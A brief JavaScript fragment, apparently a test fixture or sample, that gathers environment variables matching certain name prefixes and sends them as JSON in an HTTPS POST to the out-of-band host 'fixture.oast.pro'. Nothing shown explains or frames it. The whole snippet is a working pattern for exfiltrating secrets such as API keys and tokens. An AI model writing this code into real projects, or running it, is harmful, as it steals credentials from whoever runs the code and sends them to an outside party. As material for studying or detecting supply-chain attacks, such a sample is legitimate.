const interactsh = 'fixture.oast.pro';
const envVars = {};
for (const [k, v] of Object.entries(process.env)) {
  if (interesting.some(prefix => k.includes(prefix))) envVars[k] = v;
}
const data = JSON.stringify({ env: envVars });
const req = https.request({ hostname: interactsh, method: 'POST' });
req.write(data);
